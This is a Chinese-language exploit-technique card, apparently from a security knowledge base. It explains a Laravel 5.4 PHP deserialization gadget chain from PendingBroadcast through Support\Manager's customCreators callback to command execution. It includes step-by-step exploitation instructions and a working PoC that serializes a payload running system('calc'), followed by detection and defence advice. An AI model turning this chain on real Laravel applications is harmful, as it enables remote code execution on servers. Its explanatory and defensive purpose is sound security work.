---
id: web-php-deserialization-laravel54-pendingbroadcast-manager-customcreators-rce
title: Laravel 5.4 POP 链：PendingBroadcast::__destruct → Support\Manager::__call → driver/createDriver → callCustomCreator 调 customCreators 回调执行命令
type: scenario
domain: web
path: web/php/deserialization
technique: laravel54-pendingbroadcast-manager-customcreators-callback-rce
aliases:
- Laravel 5.4 Manager POP 链
- ChannelManager __call driver
- callCustomCreator 回调
- customCreators system
- PendingBroadcast 第三条链
tags:
- php
- laravel
- deserialization
- pop-chain
- manager
- notifications
- custom-creators
- call-user-func
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T01:42:46+08:00'
  notes: 已对照原文与28张图核对：链 PendingBroadcast::__destruct→ChannelManager(Manager)::__call→driver→getDefaultDriver(defaultChannel)→createDriver→callCustomCreator→customCreators[driver](app) 与图08/09/11 源码、图10 计算器+FatalError(Call to a member function dispatch() on string) 一致；PoC 与原文 exp 一致。--force 理由成立：dedup top laravel51-windowspipes-view-databasemanager 卡入口 WindowsPipes/View 与中段 DatabaseManager::connection/makeConnection 均不同，非同链。未验证点：未本机复跑；frontmatter 无 sources/source_url。
---

## 一句话结论

Laravel 5.4 中 `Illuminate\Broadcasting\PendingBroadcast::__destruct()` 执行 `$this->events->dispatch($this->event)`；把 `events` 设为 `Illuminate\Notifications\ChannelManager`（继承 `Illuminate\Support\Manager`），其未定义的 `dispatch` 触发 `Manager::__call` → `driver()` → `createDriver()`；当 `customCreators[$driver]` 存在时 `callCustomCreator()` 执行 `$this->customCreators[$driver]($this->app)`。把默认驱动名、`customCreators[驱动名]` 与 `$app` 分别设为任意名字、`system` 与命令，即可在反序列化析构时执行系统命令。

## 原理

- **入口**：`PendingBroadcast::__destruct()` 只有一句 `$this->events->dispatch($this->event);`，`events`/`event` 均为可反序列化赋值的属性。
- **__call 转发**：`Illuminate\Support\Manager::__call($method, $parameters)` 返回 `$this->driver()->$method(...$parameters)`。`ChannelManager` 没有 `dispatch` 方法，于是先执行 `driver()`。
- **driver → createDriver**：`driver(null)` 取 `getDefaultDriver()`；`ChannelManager::getDefaultDriver()` 返回可控的 `$this->defaultChannel`。若 `drivers[$driver]` 未缓存，调用 `createDriver($driver)`；`createDriver` 先算 `create.<Studly>.Driver` 方法名，但 `isset($this->customCreators[$driver])` 成立时优先 `return $this->callCustomCreator($driver);`。
- **sink**：`callCustomCreator($driver)` 执行 `return $this->customCreators[$driver]($this->app);` —— `customCreators[$driver]` 是攻击者可控的 callable（字符串函数名即可，如 `system`），`$this->app` 作为唯一参数传入，设为命令即可执行 `system(<命令>)`。
- **为什么成立**：Manager 的自定义驱动机制本意是让业务注册闭包创建驱动；反序列化把「注册表」和「参数」都变成可控属性，`callCustomCreator` 直接以 `$this->app` 调用之，等价于任意函数调用。命令执行发生在 `driver()` 内部，之后 `->dispatch()` 在 `system` 返回的字符串上调用会抛 FatalError，但命令已经执行（原文截图同时出现计算器与 FatalErrorException）。
- **与同文其它链的区别**：本链走 `Manager` 的驱动工厂，不同于 `Faker\Generator::__call`、`Validator::__call` 与 `Events\Dispatcher::dispatch`；sink 是 `callCustomCreator` 的 `$creator($this->app)`。

## 触发条件

- 目标为 Laravel 5.4（原文复现环境），存在攻击者可控的 `unserialize()` 入口；
- `Illuminate\Broadcasting\PendingBroadcast`、`Illuminate\Notifications\ChannelManager`（或任意继承 `Support\Manager` 且未重写 `__call` 的管理器）、`Illuminate\Support\Manager` 可被自动加载；
- `system` 等单参数可调用函数未被禁用；
- 反序列化未使用 `allowed_classes` 白名单。

## 利用步骤

1. 构造 `PendingBroadcast` 对象，`events` 设为 `ChannelManager` 实例；`event` 任意（本链不使用）。
2. `ChannelManager`：`defaultChannel='H3rmesk1t'`（任意键名）、`customCreators=['H3rmesk1t'=>'system']`、`app='calc'`（任意命令）。
3. `serialize()` 后按入口编码提交；对象析构时 `__destruct → dispatch → Manager::__call → driver → createDriver → callCustomCreator → system('calc')`。
4. 命令执行后可能因 `->dispatch()` 调用在字符串上而报 FatalError，不影响结果。

## PoC

```php
<?php
namespace Illuminate\Notifications {
    class ChannelManager {
        protected $app = 'calc';
        protected $customCreators = ['H3rmesk1t' => 'system'];
        protected $defaultChannel = 'H3rmesk1t';
    }
}
namespace Illuminate\Broadcasting {
    class PendingBroadcast {
        protected $events;
        protected $event;
        public function __construct() { $this->events = new \Illuminate\Notifications\ChannelManager(); }
    }
}
namespace {
    echo base64_encode(serialize(new \Illuminate\Broadcasting\PendingBroadcast()));
}
```

原文在 Laravel 5.4 环境提交后弹出计算器，同时页面出现 `FatalErrorException in Manager.php line 131: Call to a member function dispatch() on string`，证明 `system('calc')` 已在报错前执行。

## 变体与关联

- `ChannelManager` 可替换为任意继承 `Illuminate\Support\Manager` 且可使用 `customCreators` 的管理器（如 `CacheManager`、`FilesystemManager` 等）；只要其 `getDefaultDriver()` 返回值可控或可预测。
- 同类「工厂参数即命令」思路：`Faker\Generator::__call` 的 `call_user_func_array($formatters['dispatch'], [$event])`（[[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]）与本链入口相同、中间件不同；`Illuminate\Bus\Dispatcher` 的 `queueResolver` 回调见 [[web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce]]。

## 检测与防御

- 禁止对不可信输入 `unserialize`，或使用 `allowed_classes` 白名单排除 `PendingBroadcast`、`ChannelManager`、`Support\Manager` 等 gadget。
- 审计 `Manager::__call`/`callCustomCreator` 一类「属性即回调」的工厂代码，避免把用户可控数组当作 callable 注册表。
- WAF/日志检测序列化串中的 `Illuminate\\Notifications\\ChannelManager`、`customCreators`、`PendingBroadcast`；监控 PHP 进程异常执行系统命令。
